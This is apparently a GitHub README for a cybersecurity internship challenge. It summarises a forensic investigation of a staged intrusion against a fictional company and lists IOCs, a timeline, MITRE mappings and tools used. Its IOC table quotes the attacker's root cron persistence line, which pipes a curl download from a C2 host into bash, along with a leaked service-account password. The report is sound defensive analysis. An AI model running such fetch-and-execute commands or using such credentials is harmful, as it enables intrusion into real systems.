# Operation DarkLeaf — End-to-End Incident Investigation & Digital Forensics Report

![Status](https://img.shields.io/badge/Status-Completed-brightgreen)
![Domain](https://img.shields.io/badge/Domain-Digital%20Forensics%20%26%20Incident%20Response-blue)
![Framework](https://img.shields.io/badge/Framework-MITRE%20ATT%26CK%20%7C%20Cyber%20Kill%20Chain-red)

**Tekloomy Cybersecurity & Ethical Hacking Internship — Final Shortlisting Challenge**  
**Analyst:** G. H. Satya Bhargav Reddy ([`@GREYHATTER225`](https://github.com/GREYHATTER225))  
**Target Organization:** BrightLeaf Organics (`10.10.0.0/24`)  
**Threat Actor:** DarkLeaf (`45.77.201.9` / `update.darkleaf-c2.net`)  

---

## Overview

This repository contains the complete forensic reconstruction, cross-artifact attack timeline, MITRE ATT&CK mapping, risk register, detection rules (Splunk SPL & Sigma), and incident response playbook for **Operation DarkLeaf**—a multi-stage intrusion affecting **BrightLeaf Organics**.

Three independent forensic artifacts were analyzed and correlated into a single incident narrative:
* **`evidence_network.pcap`** — Subnet packet capture analyzed with `tshark` and Wireshark
* **`evidence_auth.log`** — Linux SSH and `sudo`/`cron` authentication log from `appserver01`
* **`evidence_disk.img`** — 4.0 MB FAT12 shared-drive disk image verified via SHA-256 and analyzed with The Sleuth Kit (`fls` / `icat`)

> **Full Report:** [`TEKLOOMY CYBER SECURITY INTERNSHIP.pdf`](./TEKLOOMY%20CYBER%20SECURITY%20INTERNSHIP.pdf)

---

## Key Investigation Findings & IOCs

| Indicator / Artifact | Value / Detail | Investigation Significance |
| :--- | :--- | :--- |
| **External Attacker / C2 IP** | `45.77.201.9` | Originates SSH password spray, hosts `/gate.php`, and receives C2 beacons |
| **Obfuscated C2 Domain** | `update.darkleaf-c2.net` | Base64-decoded from `X-Update: dXBkYXRlLmRhcmtsZWFmLWMyLm5ldA==` |
| **Decoy HTTP Host Header** | `cdn-mirror.example` | Used in 20-second HTTP GET beacons (`/gate.php?id=BL12`) from `10.10.0.12` |
| **Exposed Service Account** | `backup_svc` / `Spr1ng#Backup2026` | Captured in cleartext over TCP Port 21 (FTP) between `10.10.0.12` and `10.10.0.20` |
| **Compromised Linux Host** | `appserver01` | Breached at `Dec 01 02:41:22` after a 10-account SSH password spray (`02:41:01–02:41:19`) |
| **Persistence Mechanism** | `curl -s http://45.77.201.9/gate.php \| bash` | Installed via `sudo /usr/bin/crontab -e` and executed by root `CRON` at `02:42:06` |
| **Disk Image SHA-256** | `048d855597d5345e58498caa71e8959862c694f38b7392ead7aac342998162de` | Verified bit-for-bit integrity prior to filesystem carving |
| **Deleted Staging Manifest** | `_TAGING.TXT` (Inode 6, originally `STAGING.TXT`) | Lists staged files `customers.csv`, `payroll_2026.xlsx`, and `vpn_keys.zip` |

---

## Evidence Walkthrough & Terminal Verification

### 1. Network Forensics (`evidence_network.pcap`)
* **Reconnaissance & Open Ports:** Identified external communication with `45.77.201.9` and confirmed open TCP ports **21 (FTP)**, **22 (SSH)**, and **445 (SMB)** on `10.10.0.20`.
* **Cleartext FTP Credential Leak:** Recovered `USER backup_svc` and `PASS Spr1ng#Backup2026` (`230 Login successful`) in plaintext over port 21.
* **HTTP C2 Beaconing:** Uncovered automated 20-second HTTP GET beacons from `10.10.0.12` to `45.77.201.9` (`/gate.php?id=BL12`) hiding `update.darkleaf-c2.net` inside a Base64-encoded `X-Update` header.

![Network Conversation and Open Ports](Screenshot%202026-12-03%20140248.png)
![Cleartext FTP Credential Capture](Screenshot%202026-12-03%20143057.png)
![HTTP C2 Beaconing and Base64 Decoding](Screenshot%202026-12-03%20145017.png)

### 2. Host Authentication Log Analysis (`evidence_auth.log`)
* **SSH Password Spray (`T1110.003`):** Detected 10 rapid failed SSH attempts from `45.77.201.9` across 10 accounts (`02:41:01`–`02:41:19`), followed by a successful login as `backup_svc` at `02:41:22`.
* **Privilege Escalation & Root Cron Persistence (`T1548.003` / `T1053.003`):** `backup_svc` escalated to `root` via `sudo /bin/bash` (`02:41:42`), edited the root crontab (`02:41:51`), and triggered remote payload execution (`02:42:06`).

![SSH Password Spray Analysis](Screenshot%202026-12-03%20145115.png)
![Privilege Escalation and Root Cron Persistence](Screenshot%202026-12-03%20145543.png)

### 3. Disk Forensics & Deleted Artifact Recovery (`evidence_disk.img`)
* **Integrity & Filesystem Inspection:** Verified the SHA-256 hash and enumerated the FAT12 directory tree with `fls -r -p`, revealing deleted inode 6 (`_TAGING.TXT`).
* **Manifest Extraction:** Carved inode 6 with `icat` to recover the attacker's staging list (`customers.csv`, `payroll_2026.xlsx`, `vpn_keys.zip`) and exfiltration target (`45.77.201.9`).

![Disk Hash and Filesystem Enumeration](Screenshot%202026-12-03%20150152.png)
![Deleted Inode Extraction](image.png)

---

## Repository Contents

* [`TEKLOOMY CYBER SECURITY INTERNSHIP.pdf`](./TEKLOOMY%20CYBER%20SECURITY%20INTERNSHIP.pdf) — Final formatted forensic investigation report (Executive Summary, Technical Phases, Timeline, Kill Chain & MITRE ATT&CK, Risk Register, Splunk/Sigma Detection Rules, and IR Playbook)
* [`TEKLOOMY CYBER SECURITY INTERNSHIP.docx`](./TEKLOOMY%20CYBER%20SECURITY%20INTERNSHIP.docx) — Editable report source document
* `Screenshot 2026-12-03 *.png` / `image.png` — Terminal verification screenshots across `tshark`, `grep`/`awk`, `sha256sum`, `fls`, and `icat`

---

## Tools & Frameworks Used

* **Network Analysis:** `tshark`, Wireshark
* **Log & Text Forensics:** `grep`, `awk`, `sort`, `uniq`, `base64`
* **Disk Forensics:** `sha256sum`, `file`, `strings`, The Sleuth Kit (`fls`, `icat`)
* **Threat Modeling & Detection:** MITRE ATT&CK, Cyber Kill Chain, Splunk SPL, Sigma
